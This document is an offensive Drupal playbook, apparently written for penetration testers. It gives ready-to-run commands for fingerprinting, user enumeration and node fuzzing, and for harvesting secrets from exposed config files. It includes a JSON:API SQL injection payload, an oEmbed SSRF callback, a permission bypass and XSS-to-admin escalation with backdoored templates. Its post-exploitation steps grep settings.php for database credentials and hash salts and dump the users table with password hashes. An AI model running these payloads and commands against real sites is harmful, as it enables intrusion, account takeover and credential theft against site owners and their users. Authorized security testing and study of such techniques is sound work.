# Drupal Field Playbook

## Fingerprint the CMS

**When to use:** First step on any target where the platform is unconfirmed, to decide which of the techniques below apply.

1. Request the homepage and grep the generator meta tag.
2. Request a known node route to confirm the content-entity route convention (`/node/<id>`), noting that path aliases can mask it.

```bash
curl -s https://www.drupal.org/ | grep 'content="Drupal'
curl -s https://drupal-site.com/node/1
```

## Version discovery via CHANGELOG.txt

**When to use:** Drupal 7.x and older installs, or any install where the file is still readable — needed to select version-specific exploits.

**Preconditions:** File readable over HTTP. Drupal 8+ ships it but blocks access by default.

1. Fetch the changelog and read the first two lines for the version and release date.
2. If blocked, treat version as unknown and continue with behavioral probing.

```bash
curl -s http://drupal-site.local/CHANGELOG.txt | grep -m2 ""
# Drupal 7.57, 2018-02-21
```

## Username enumeration

**When to use:** You need valid usernames for login attacks, password reset, or access to a low-privilege account (required for the bulk-content-action technique below).

**Preconditions:** At least one of the three discovery paths returns distinguishable output.

Drupal ships three default roles, each with site-configurable permissions: Administrator (full control), Authenticated User (log in and perform permitted actions such as adding/editing articles), Anonymous (unauthenticated visitors; by default read-only).

| Path | Action | Signal |
|---|---|---|
| Profile probing | Request `/user/1`, `/user/2`, `/user/3` | Divergent status, body, redirect, or timing |
| Registration | Open `/user/register`, submit an existing username | Server error states the name is taken |
| Password reset | Trigger a reset for a username | Server error states the user does not exist |

```bash
for i in 1 2 3; do curl -s -o /dev/null -w "%{http_code} %{size_download} %{time_total}\n" https://drupal-site.com/user/$i; done
```

## Hidden node pages

**When to use:** You need unauthenticated content that is not linked from navigation (drafted, orphaned, or old nodes exposed by ID).

1. Fuzz `/node/<n>` over an ID range.
2. Capture any non-404 responses and their titles.

```bash
for i in $(seq 1 1000); do code=$(curl -s -o /dev/null -w "%{http_code}" https://drupal-site.com/node/$i); [ "$code" != "404" ] && echo "$i $code"; done
```

## Exposed configuration sync and service files

**When to use:** The site exposes `config/sync/` or core service definitions — a fast, high-yield way to enumerate enabled modules, service settings, and secret-bearing YAML before any exploitation.

**Preconditions:** Directory/file exposure (often left in place after deployment or from a misconfigured `settings.php` `config_sync_directory`).

1. Fetch the module list and core service definitions.
2. Read each returned YAML and pull out anything containing credentials, endpoints, API keys, mail transports, or third-party service configs.
3. Fetch every referenced config file for further detail.

```bash
curl -s https://example.com/config/sync/core.extension.yml
curl -s https://example.com/core/core.services.yml
curl -s https://example.com/config/sync/swiftmailer.transport.yml
```

## Automated fingerprinting with droopescan

**When to use:** Fast triage of CMS version, modules, and themes across many hosts or to cross-check manual findings.

1. Run the Drupal module against the target.
2. Manually validate every hit — content filtering, WAFs, and customized paths produce false positives and false negatives.

```bash
droopescan scan drupal -u http://drupal-site.local
```

## JSON:API filter-key injection (PostgreSQL)

**When to use:** You need to confirm an unauthenticated SQL injection and you want a low-noise boolean differential rather than data extraction.

**Preconditions:** All must hold — PostgreSQL backend (does **not** apply to MySQL/MariaDB), JSON:API module enabled, an exposed JSON:API resource, and an unpatched core release (fixed by SA-CORE-2026-004). The flaw lives in the **array key** following `filter[...][condition][value]`, not in the submitted value.

1. Locate a published content type under `/jsonapi/node/` (e.g. `article`) and send `Accept: application/vnd.api+json`.
2. Send a control request with an ordinary filter value.
3. Send an equivalent request whose filter value array key carries SQL syntax, using `/**/` in place of spaces to survive URL encoding.
4. Send a **false** condition as the second control (not just true).
5. Compare **response bodies**, not status codes, between the ordinary, true, and false conditions. A repeatable body difference confirms the injection.
6. Escalate to the general SQL injection workflow for data extraction.

```http
GET /jsonapi/node/article?filter[f][condition][path]=title&filter[f][condition][operator]=IN&filter[f][condition][value][0]=probe
GET /jsonapi/node/article?filter[f][condition][path]=title&filter[f][condition][operator]=IN&filter[f][condition][value][1))/**/OR/**/TRUE/**/OR/**/1=1/**/OR/**/((1=1]=probe
```

Inconclusive when the content type is missing, JSON:API is disabled, or the backend is not PostgreSQL.

## oEmbed URL discovery SSRF

**When to use:** You hold an account that can create or edit a **Remote video** media item, and you want to prove the server issues outbound requests to a URL you control.

**Preconditions:** A user account permitted to create/edit Remote video media. The vulnerability is in **URL discovery** of oEmbed — ordinary providers listed in `providers.json` do not exercise this path.

1. Host a page on infrastructure you control containing an oEmbed discovery link.
2. Create or edit a Remote video media item and submit your page URL as the media source.
3. Watch your own server logs for an inbound request from the Drupal server to **both** your page URL and the oEmbed JSON endpoint.
4. Treat the SSRF as confirmed by the callback even if the media form later rejects the item — the fetch may already have happened.
5. Post-fix: sites still using URL discovery must whitelist hosts via `media_oembed_discovery_trusted_host_patterns` in `settings.php`; confirm the pattern list before testing.

```html
<link rel="alternate" type="application/json+oembed" href="https://callback.example/oembed">
```

## Bulk content actions crossing edit permissions

**When to use:** You have a low-privilege account that can edit content and reach `/admin/content` or a Views page exposing bulk operations; you want to test whether bulk actions bypass field-level edit restrictions.

**Preconditions:** Low-privilege authenticated account with content-edit access and access to the bulk-action UI. Patched versions require **Administer content** for these core actions.

1. Create or pick a test node you can edit.
2. Apply a bulk action to that node from the bulk-action list (e.g. `Publish`, `Unpublish`, `Promote to front page`, `Make sticky`).
3. Apply the equivalent change through the node's own edit form, for comparison.
4. Re-read the node state in a **separate request** after the bulk action. Visibility of the action is not proof of the state change.

```
Bulk action (unpatched):  Unpublish → node becomes unpublished even if the account cannot set the status field itself.
Patched:                these core actions require the "Administer content" permission.
```

## RCE via web console

**When to use:** You already have administrative or console access to the site — a direct path to command execution.

1. Open the Drupal web console (Development → Web Console, or the admin-only console route).
2. Execute commands and validate output before using the session for further steps.

## XSS to RCE escalation with Drupalwned

**When to use:** You have found an XSS (or another low-severity foothold) and want to turn it into an administrative user or remote code execution.

**Preconditions:** XSS execution in the context of a privileged victim, or an existing low-privileged session. Documented targets cover Drupal 7.x–10.x; confirm the installed version is in range.

1. Use the tool's privilege-escalation module to create an administrative user in Drupal.
2. Use the tool's template-upload module to upload backdoored templates into Drupal for code execution.
3. Validate the resulting admin account or uploaded template by direct request.

## Post-exploitation: read settings.php

**When to use:** You have RCE or filesystem read and need the database credentials and hash salt.

**Preconditions:** Shell access on the host (or a file-read primitive able to run this search).

1. Search the filesystem for `settings.php` and grep the credential and connection keys.

```bash
find / -name settings.php -exec grep "drupal_hash_salt\|'database'\|'username'\|'password'\|'host'\|'port'\|'driver'\|'prefix'" {} \; 2>/dev/null
```

## Post-exploitation: dump the users table

**When to use:** You have database credentials (from `settings.php` or elsewhere) and need the full user list, including password hashes.

**Preconditions:** Database client access to the Drupal database. Replace the prefix with the one found in `settings.php` (e.g. `drupal_`).

```bash
mysql -u drupaluser --password='2r9u8hu23t532erew' -e 'use drupal; select * from users'
```
